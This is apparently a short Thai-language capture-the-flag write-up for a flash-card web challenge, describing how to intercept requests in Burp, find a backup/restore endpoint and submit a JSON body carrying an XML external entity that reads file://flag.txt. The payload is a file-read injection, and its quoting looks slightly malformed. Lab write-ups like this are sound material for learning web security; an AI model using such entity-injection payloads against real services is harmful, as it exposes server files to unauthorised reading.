# Restore xml flash card!
> ครั้งนี้เว็บทานูกิมีปุ่มให้กด **Export Backup** ! 

1. เข้า burp ไปดัก request พอได้แล้วลองเปลี่ยนจาก get > post มันจะขึ้น endpoint อันที่สามารถ backup ให้
2. response หลังจากที่ส่งมาเป็น **json** แต่ content-type ตรง body เป็นอะไรก็ไม่รู้ เปลี่ยนให้เป็น json ก่อนนะ
3. แล้วก็เพิ่มส่วนนี้เข้าไป
 ```xml
{
	"name": "test",
	"description": "test",
	"category": "test",
	"dtd": "<!ENTITY test SYSTEM \"file://flag.txt"\>",
	"cards": [{
		"front": "&test;",
		"back": "test"
	}]
}
 ```
 * **dtd** : document type definition
 * ใส่ \ ...\ ครอบไว้เพื่อไม่ให้โปรแกรมเข้าใจผิดว่าจบประโยค
